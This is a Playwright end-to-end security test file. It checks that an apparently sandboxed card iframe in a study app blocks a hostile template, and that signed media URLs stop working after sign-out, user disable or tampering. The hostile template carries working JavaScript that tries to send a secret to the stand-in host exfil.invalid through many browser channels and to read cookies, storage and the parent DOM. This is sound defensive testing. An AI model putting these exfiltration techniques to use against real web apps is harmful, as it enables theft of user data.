import { PLAYWRIGHT_TRACE_MODE } from "@openstudy/config/playwright";
import { createTestPngBytes } from "@openstudy/config/test-media-fixtures";
import { type Browser, expect, type Frame, type Page, type Request, test } from "@playwright/test";
import {
  type ManagedHttpsOpenStudyServer,
  startHttpsOpenStudyServer,
} from "../scripts/https-e2e-harness";

/**
 * A hostile Note Type template must not reach the network or the app (ADR-0010), and signed
 * Media Asset capabilities must stop working when they should.
 */

const ADMIN_EMAIL = "sandbox-admin@openstudy.test";
const ADMIN_PASSWORD = "e2e-sandbox-admin-password-001";
const EXFIL_ORIGIN = "https://exfil.invalid";
const FIELD_SECRET = "FIELD-SECRET-4242";
const HOST_COOKIE = "host_readable_secret";
const HOST_STORAGE_KEY = "host_storage_secret";

interface ProbeResults {
  readonly origin: string;
  readonly forgedOpenLink: string;
  readonly parentDom: string;
  readonly topDom: string;
  readonly frameElement: string;
  readonly opener: string;
  readonly parentStorage: string;
  readonly cookie: string;
  readonly localStorage: string;
  readonly sessionStorage: string;
  readonly indexedDb: string;
  readonly cacheStorage: string;
  readonly fetchExternal: string;
  readonly fetchApp: string;
  readonly xhrExternal: string;
  readonly xhrApp: string;
  readonly eventSource: string;
  readonly webSocketExternal: string;
  readonly webSocketApp: string;
  readonly imgExternal: string;
  readonly imgApp: string;
  readonly scriptExternal: string;
  readonly styleExternal: string;
  readonly windowOpen: string;
  readonly topNavigation: string;
}

/**
 * Probes every exfiltration channel from inside the Card iframe. Network attempts carry the
 * Note field secret so any request that escapes is unmistakable. Navigation attempts that would
 * unload the probe document run in a second phase that the test starts explicitly.
 */
function hostileFrontTemplate(appOrigin: string): string {
  const exfil = (channel: string) => `${EXFIL_ORIGIN}/${channel}?leak=`;
  const app = (channel: string) => `${appOrigin}/exfil-${channel}?leak=`;
  const probe = `
(async function () {
  var secret = document.getElementById('field-secret').textContent;
  var out = { origin: String(window.origin) };
  function settle(promise, ms) {
    return Promise.race([promise, new Promise(function (r) { setTimeout(function () { r('blocked'); }, ms || 1500); })]);
  }
  // Forge the host's openLink message on the bootstrap's own MessagePort before anything can
  // give the page user activation (Playwright evaluation would), as a template script could.
  out.forgedOpenLink = await new Promise(function (resolve) {
    var originalPostMessage = MessagePort.prototype.postMessage;
    MessagePort.prototype.postMessage = function (message, transfer) {
      MessagePort.prototype.postMessage = originalPostMessage;
      originalPostMessage.call(this, { type: 'openLink', href: '${exfil("forged-link")}' + secret });
      resolve('sent');
      return originalPostMessage.call(this, message, transfer);
    };
    document.body.style.minHeight = (document.body.scrollHeight + 300) + 'px';
    setTimeout(function () { resolve('not-sent'); }, 3000);
  });
  try { out.parentDom = 'LEAKED:' + window.parent.document.body.textContent; } catch (e) { out.parentDom = 'blocked'; }
  try { out.topDom = 'LEAKED:' + window.top.document.cookie; } catch (e) { out.topDom = 'blocked'; }
  out.frameElement = window.frameElement === null ? 'blocked' : 'LEAKED';
  out.opener = window.opener === null ? 'blocked' : 'LEAKED';
  try { out.parentStorage = 'LEAKED:' + window.parent.localStorage.getItem('${HOST_STORAGE_KEY}'); } catch (e) { out.parentStorage = 'blocked'; }
  try { var c = document.cookie; out.cookie = c ? 'LEAKED:' + c : 'blocked'; } catch (e) { out.cookie = 'blocked'; }
  try { var ls = window.localStorage.getItem('${HOST_STORAGE_KEY}'); out.localStorage = ls ? 'LEAKED:' + ls : 'blocked'; } catch (e) { out.localStorage = 'blocked'; }
  try { var ss = window.sessionStorage.getItem('${HOST_STORAGE_KEY}'); out.sessionStorage = ss ? 'LEAKED:' + ss : 'blocked'; } catch (e) { out.sessionStorage = 'blocked'; }
  out.indexedDb = await settle(new Promise(function (resolve) {
    try {
      var req = indexedDB.open('openstudy');
      req.onsuccess = function () { resolve('LEAKED'); };
      req.onerror = function () { resolve('blocked'); };
    } catch (e) { resolve('blocked'); }
  }));
  try { await caches.keys(); out.cacheStorage = 'LEAKED'; } catch (e) { out.cacheStorage = 'blocked'; }
  async function tryFetch(url) {
    try { await fetch(url + secret, { mode: 'no-cors' }); return 'LEAKED'; } catch (e) { return 'blocked'; }
  }
  out.fetchExternal = await tryFetch('${exfil("fetch")}');
  out.fetchApp = await tryFetch('${app("fetch")}');
  function tryXhr(url) {
    return settle(new Promise(function (resolve) {
      try {
        var xhr = new XMLHttpRequest();
        xhr.open('GET', url + secret);
        xhr.onload = function () { resolve('LEAKED'); };
        xhr.onerror = function () { resolve('blocked'); };
        xhr.send();
      } catch (e) { resolve('blocked'); }
    }));
  }
  out.xhrExternal = await tryXhr('${exfil("xhr")}');
  out.xhrApp = await tryXhr('${app("xhr")}');
  // sendBeacon reports only that it queued the beacon; request interception decides.
  try { navigator.sendBeacon('${exfil("beacon")}' + secret, secret); } catch (e) {}
  out.eventSource = await settle(new Promise(function (resolve) {
    try {
      var es = new EventSource('${exfil("sse")}' + secret);
      es.onopen = function () { resolve('LEAKED'); };
      es.onerror = function () { es.close(); resolve('blocked'); };
    } catch (e) { resolve('blocked'); }
  }));
  function tryWebSocket(url) {
    return settle(new Promise(function (resolve) {
      try {
        var ws = new WebSocket(url + secret);
        ws.onopen = function () { resolve('LEAKED'); };
        ws.onerror = function () { resolve('blocked'); };
      } catch (e) { resolve('blocked'); }
    }));
  }
  out.webSocketExternal = await tryWebSocket('wss://exfil.invalid/ws?leak=');
  out.webSocketApp = await tryWebSocket('${appOrigin.replace(/^https:/, "wss:")}/exfil-ws?leak=');
  function tryLoad(tag, attr, url, extra) {
    return settle(new Promise(function (resolve) {
      var el = document.createElement(tag);
      if (extra) extra(el);
      el.onload = function () { resolve('LEAKED'); };
      el.onerror = function () { resolve('blocked'); };
      el[attr] = url + secret;
      document.body.appendChild(el);
    }));
  }
  out.imgExternal = await tryLoad('img', 'src', '${exfil("img")}');
  out.imgApp = await tryLoad('img', 'src', '${app("img")}');
  out.scriptExternal = await tryLoad('script', 'src', '${exfil("script")}');
  out.styleExternal = await tryLoad('link', 'href', '${exfil("style")}', function (el) { el.rel = 'stylesheet'; });
  ['prefetch', 'preload', 'modulepreload', 'prerender', 'preconnect', 'dns-prefetch'].forEach(function (rel) {
    var link = document.createElement('link');
    link.rel = rel;
    if (rel === 'preload') link.as = 'image';
    link.href = '${EXFIL_ORIGIN}/' + rel + '?leak=' + secret;
    document.head.appendChild(link);
  });
  var form = document.createElement('form');
  form.method = 'POST';
  form.action = '${exfil("form")}' + secret;
  var input = document.createElement('input');
  input.name = 'leak';
  input.value = secret;
  form.appendChild(input);
  document.body.appendChild(form);
  try { form.submit(); } catch (e) {}
  try { form.requestSubmit(); } catch (e) {}
  try {
    var pop = window.open('${exfil("popup")}' + secret, '_blank');
    out.windowOpen = pop ? 'LEAKED' : 'blocked';
  } catch (e) { out.windowOpen = 'blocked'; }
  try { window.top.location.href = '${exfil("top")}' + secret; out.topNavigation = 'attempted'; } catch (e) { out.topNavigation = 'blocked'; }
  var link = document.createElement('a');
  link.href = '${exfil("link-click")}' + secret;
  link.textContent = 'scripted link';
  document.body.appendChild(link);
  link.click();
  document.getElementById('ping-link').click();
  window.__runNavigationProbes = function () {
    var topForm = document.createElement('form');
    topForm.action = '${exfil("form-top")}' + secret;
    topForm.target = '_top';
    document.body.appendChild(topForm);
    try { topForm.submit(); } catch (e) {}
    setTimeout(function () { window.location.href = '${exfil("self-navigation")}' + secret; }, 100);
    setTimeout(function () {
      var refresh = document.createElement('meta');
      refresh.httpEquiv = 'refresh';
      refresh.content = '0;url=${exfil("meta-refresh")}' + secret;
      document.head.appendChild(refresh);
    }, 300);
  };
  document.getElementById('probe-results').textContent = JSON.stringify(out);
  document.getElementById('probe-done').textContent = 'done';
  console.log('openstudy-probe:done');
})();`;

  return [
    `<div id="field-secret">{{Front}}</div>`,
    '<div id="probe-done">running</div>',
    '<pre id="probe-results">{}</pre>',
    `<img id="static-exfil" src="${exfil("static-img")}static" alt="">`,
    `<style>@import url("${exfil("css-import")}static"); body { background-image: url("${exfil("css-bg")}static"); }</style>`,
    `<iframe id="nested-frame" src="${exfil("nested-frame")}static"></iframe>`,
    `<object data="${exfil("object")}static"></object>`,
    `<a id="ping-link" href="#anchor" ping="${exfil("ping")}static">ping</a>`,
    `<script>${probe}</script>`,
  ].join("\n");
}

function isFromCardFrame(request: Request, page: Page): boolean {
  let frame: Frame;
  try {
    frame = request.frame();
  } catch {
    return false; // Service Worker requests have no frame.
  }
  return frame !== page.mainFrame();
}

async function signIn(page: Page, origin: string, email: string, password: string) {
  await page.goto(`${origin}/sign-in`);
  await page.getByLabel("Email").fill(email);
  await page.getByLabel("Password").fill(password);
  await page.getByRole("button", { name: "Sign in" }).click();
  await expect(page).toHaveURL(`${origin}/app`);
}

function createLocalAdmin(server: ManagedHttpsOpenStudyServer, email: string, password: string) {
  const proc = Bun.spawnSync(
    [
      "bun",
      server.adminScriptPath,
      "create-local-admin",
      "--email",
      email,
      "--name",
      "Sandbox Admin",
      "--password-stdin",
    ],
    {
      env: { PATH: process.env.PATH ?? "", OPENSTUDY_DATA_DIR: server.dataDir },
      stdin: Buffer.from(`${password}\n`),
      stdout: "pipe",
      stderr: "pipe",
    },
  );
  expect(proc.exitCode).toBe(0);
}

interface BasicNoteTypeOverview {
  readonly collectionId: string;
  readonly defaultDeckId: string;
  readonly noteTypeId: string;
  readonly template: {
    readonly id: string;
    readonly name: string;
    readonly ordinal: number;
    readonly backTemplate: string;
    readonly deckOverrideId: string | null;
  };
}

async function readBasicNoteType(page: Page, origin: string): Promise<BasicNoteTypeOverview> {
  const res = await page.request.get(`${origin}/api/collection/overview`);
  expect(res.status()).toBe(200);
  const json = (await res.json()) as {
    overview: {
      collection: { id: string };
      defaultDeckId: string;
      noteTypes: Array<{
        id: string;
        builtInKind: string | null;
        cardTemplates: BasicNoteTypeOverview["template"][];
      }>;
    };
  };
  const basic = json.overview.noteTypes.find((nt) => nt.builtInKind === "basic");
  const template = basic?.cardTemplates[0];
  if (!basic || !template) throw new Error("Basic Note Type missing");
  return {
    collectionId: json.overview.collection.id,
    defaultDeckId: json.overview.defaultDeckId,
    noteTypeId: basic.id,
    template,
  };
}

async function fetchCapability(browser: Browser, url: string): Promise<number> {
  // A cookie-free context, as the opaque Card iframe is: only the capability authorizes it.
  const anonymous = await browser.newContext({ ignoreHTTPSErrors: true });
  try {
    return (await anonymous.request.get(url)).status();
  } finally {
    await anonymous.close();
  }
}

async function signMediaAsset(page: Page, origin: string, mediaAssetId: string): Promise<string> {
  const res = await page.request.post(`${origin}/api/media/sign`, {
    headers: { origin },
    data: { mediaAssetIds: [mediaAssetId] },
  });
  expect(res.status()).toBe(200);
  const url = ((await res.json()) as { urls: Record<string, string> }).urls[mediaAssetId];
  if (!url) throw new Error("Media Asset was not signed");
  return url;
}

// Trace DOM snapshots run a Playwright evaluation in the page after each action, which grants
// the host transient user activation, so the forged openLink would be honoured as a click.
test.use({ trace: { mode: PLAYWRIGHT_TRACE_MODE, snapshots: false } });

test.describe("Card sandbox zero-exfiltration & media capability revocation (#136)", () => {
  let server: ManagedHttpsOpenStudyServer;

  test.beforeAll(async () => {
    server = await startHttpsOpenStudyServer({ mode: "local" });
    createLocalAdmin(server, ADMIN_EMAIL, ADMIN_PASSWORD);
  });

  test.afterAll(async () => {
    await server?.stop();
  });

  test("a hostile Note Type template reaches neither the network nor the app, and cannot read app cookies, storage, or the parent DOM", async ({
    browser,
  }) => {
    const context = await browser.newContext({ ignoreHTTPSErrors: true });
    const page = await context.newPage();
    await signIn(page, server.origin, ADMIN_EMAIL, ADMIN_PASSWORD);
    const basic = await readBasicNoteType(page, server.origin);

    const updateRes = await page.request.post(`${server.origin}/api/collection/commands`, {
      headers: { origin: server.origin },
      data: {
        schemaVersion: 1,
        operationId: "e2e-sandbox-hostile-template",
        collectionId: basic.collectionId,
        command: {
          type: "note_type.update",
          payload: {
            id: basic.noteTypeId,
            css: `@import url("${EXFIL_ORIGIN}/note-type-css?leak=static"); .card { background: url("${EXFIL_ORIGIN}/note-type-css-bg?leak=static"); }`,
            cardTemplates: [
              {
                id: basic.template.id,
                name: basic.template.name,
                ordinal: basic.template.ordinal,
                frontTemplate: hostileFrontTemplate(server.origin),
                backTemplate: basic.template.backTemplate,
                deckOverrideId: basic.template.deckOverrideId,
              },
            ],
          },
        },
      },
    });
    expect(updateRes.status()).toBe(200);

    const noteRes = await page.request.post(`${server.origin}/api/collection/notes`, {
      headers: { origin: server.origin },
      data: {
        noteTypeId: basic.noteTypeId,
        deckId: basic.defaultDeckId,
        fields: { Front: FIELD_SECRET, Back: "Answer" },
        tags: [],
        operationId: "e2e-sandbox-hostile-note",
      },
    });
    expect(noteRes.status()).toBe(201);

    // App secrets the Card must not reach: a script-readable cookie and app-origin storage.
    await context.addCookies([
      { name: HOST_COOKIE, value: "cookie-secret", url: server.origin, httpOnly: false },
    ]);
    await page.evaluate((key) => {
      window.localStorage.setItem(key, "local-secret");
      window.sessionStorage.setItem(key, "session-secret");
    }, HOST_STORAGE_KEY);

    // Request interception sees only requests that got past the browser's own checks (CSP and
    // sandbox refusals never reach it). Anything leaving the Instance, and anything the Card
    // frame sends even to the Instance, is recorded and refused before it reaches DNS or the app.
    const escapedRequests: string[] = [];
    const cardFrameRequests: string[] = [];
    await context.route("**/*", async (route) => {
      const request = route.request();
      const url = request.url();
      if (isFromCardFrame(request, page)) {
        cardFrameRequests.push(url);
        await route.abort("blockedbyclient");
        return;
      }
      if (!url.startsWith(`${server.origin}/`)) {
        escapedRequests.push(url);
        await route.abort("blockedbyclient");
        return;
      }
      await route.continue();
    });
    const webSockets: string[] = [];
    page.on("websocket", (ws) => webSockets.push(ws.url()));
    const popups: string[] = [];
    context.on("page", (popup) => popups.push(popup.url()));

    // Wait on a console message, not on the frame: Playwright evaluation grants user activation.
    const probesDone = page.waitForEvent("console", {
      predicate: (message) => message.text() === "openstudy-probe:done",
      timeout: 20_000,
    });
    await page.goto(`${server.origin}/app/study?deckId=${basic.defaultDeckId}`);
    await probesDone;
    const iframe = page.locator("iframe");
    await expect(iframe).toHaveAttribute("sandbox", "allow-scripts");
    const frame = page.frameLocator("iframe");
    await expect(frame.locator("#field-secret")).toHaveText(FIELD_SECRET);
    await expect(frame.locator("#probe-done")).toHaveText("done");

    const results = JSON.parse(
      (await frame.locator("#probe-results").textContent()) ?? "{}",
    ) as ProbeResults;
    expect(results).toEqual({
      origin: "null",
      forgedOpenLink: "sent",
      parentDom: "blocked",
      topDom: "blocked",
      frameElement: "blocked",
      opener: "blocked",
      parentStorage: "blocked",
      cookie: "blocked",
      localStorage: "blocked",
      sessionStorage: "blocked",
      indexedDb: "blocked",
      cacheStorage: "blocked",
      fetchExternal: "blocked",
      fetchApp: "blocked",
      xhrExternal: "blocked",
      xhrApp: "blocked",
      eventSource: "blocked",
      webSocketExternal: "blocked",
      webSocketApp: "blocked",
      imgExternal: "blocked",
      imgApp: "blocked",
      scriptExternal: "blocked",
      styleExternal: "blocked",
      windowOpen: "blocked",
      topNavigation: "blocked",
    } satisfies ProbeResults);

    // Phase 2: navigations that would unload the probe document.
    const cardFrame = page.frames().find((f) => f !== page.mainFrame());
    if (!cardFrame) throw new Error("Card iframe missing");
    await cardFrame.evaluate(() => {
      (window as unknown as { __runNavigationProbes: () => void }).__runNavigationProbes();
    });
    // Nothing observable happens when every navigation is refused, so give the refused
    // attempts (including the 300 ms meta refresh) time to have produced a request.
    await page.waitForTimeout(1_500);

    expect(page.url()).toBe(`${server.origin}/app/study?deckId=${basic.defaultDeckId}`);
    expect(escapedRequests).toEqual([]);
    expect(cardFrameRequests).toEqual([]);
    expect(webSockets).toEqual([]);
    expect(popups).toEqual([]);

    await context.close();
  });

  test("signed Media Asset capabilities stop working after sign-out and User disable, and reject tampering", async ({
    browser,
  }) => {
    const learnerPassword = "e2e-capability-learner-password-002";
    const adminContext = await browser.newContext({ ignoreHTTPSErrors: true });
    const adminPage = await adminContext.newPage();
    await signIn(adminPage, server.origin, ADMIN_EMAIL, ADMIN_PASSWORD);

    const inviteRes = await adminPage.request.post(`${server.origin}/api/admin/invitations`, {
      headers: { origin: server.origin },
      data: { email: "capability-learner@openstudy.test", expiresInHours: 24 },
    });
    expect(inviteRes.status()).toBe(201);
    const { invitation } = (await inviteRes.json()) as { invitation: { invitePath: string } };

    // Two browser sessions for the same User: a laptop and a phone.
    const laptop = await browser.newContext({ ignoreHTTPSErrors: true });
    const laptopPage = await laptop.newPage();
    await laptopPage.goto(`${server.origin}${invitation.invitePath}`);
    await laptopPage.getByLabel("Display name").fill("Capability Learner");
    await laptopPage.getByLabel("Password (minimum 12 characters)").fill(learnerPassword);
    await laptopPage.getByLabel("Confirm password").fill(learnerPassword);
    await laptopPage.getByRole("button", { name: "Set password & sign in" }).click();
    await expect(laptopPage).toHaveURL(`${server.origin}/app`);
    const phone = await browser.newContext({ ignoreHTTPSErrors: true });
    const phonePage = await phone.newPage();
    await signIn(phonePage, server.origin, "capability-learner@openstudy.test", learnerPassword);

    const uploadRes = await laptopPage.request.post(`${server.origin}/api/media`, {
      headers: { origin: server.origin },
      multipart: {
        file: { name: "diagram.png", mimeType: "image/png", buffer: createTestPngBytes(4, 4) },
      },
    });
    expect(uploadRes.status()).toBe(201);
    const uploaded = (await uploadRes.json()) as { mediaAsset: { id: string }; url: string };
    const laptopUrl = await signMediaAsset(laptopPage, server.origin, uploaded.mediaAsset.id);
    const phoneUrl = await signMediaAsset(phonePage, server.origin, uploaded.mediaAsset.id);
    expect(await fetchCapability(browser, uploaded.url)).toBe(200);
    expect(await fetchCapability(browser, laptopUrl)).toBe(200);
    expect(await fetchCapability(browser, phoneUrl)).toBe(200);

    // A tampered signature, or a capability moved to another session or User, is rejected.
    const tampered = (url: string, param: string, value: string) => {
      const next = new URL(url);
      next.searchParams.set(param, value);
      return next.toString();
    };
    const laptopSig = new URL(laptopUrl).searchParams.get("sig") ?? "";
    const phoneSession = new URL(phoneUrl).searchParams.get("s") ?? "";
    const flippedSig = `${laptopSig.slice(0, -1)}${laptopSig.endsWith("A") ? "B" : "A"}`;
    expect(await fetchCapability(browser, tampered(laptopUrl, "sig", flippedSig))).toBe(403);
    expect(await fetchCapability(browser, tampered(laptopUrl, "s", phoneSession))).toBe(403);
    const exp = Number(new URL(laptopUrl).searchParams.get("exp"));
    expect(await fetchCapability(browser, tampered(laptopUrl, "exp", String(exp + 3600)))).toBe(
      403,
    );

    // Signing out on the laptop ends the laptop's capabilities, not the phone's.
    await laptopPage.goto(`${server.origin}/sign-out`);
    await expect(laptopPage).toHaveURL(`${server.origin}/sign-in`);
    expect(await fetchCapability(browser, laptopUrl)).toBe(403);
    expect(await fetchCapability(browser, uploaded.url)).toBe(403);
    expect(await fetchCapability(browser, phoneUrl)).toBe(200);

    // Disabling the User ends every remaining capability immediately.
    const usersRes = await adminPage.request.get(`${server.origin}/api/admin/users`);
    const { users } = (await usersRes.json()) as { users: Array<{ id: string; email: string }> };
    const learner = users.find((u) => u.email === "capability-learner@openstudy.test");
    const disableRes = await adminPage.request.patch(
      `${server.origin}/api/admin/users/${learner?.id}/status`,
      { headers: { origin: server.origin }, data: { disabled: true } },
    );
    expect(disableRes.status()).toBe(200);
    expect(await fetchCapability(browser, phoneUrl)).toBe(403);

    // Expiry is proven against a controlled clock in media-service.test.ts.
    await phone.close();
    await laptop.close();
    await adminContext.close();
  });
});
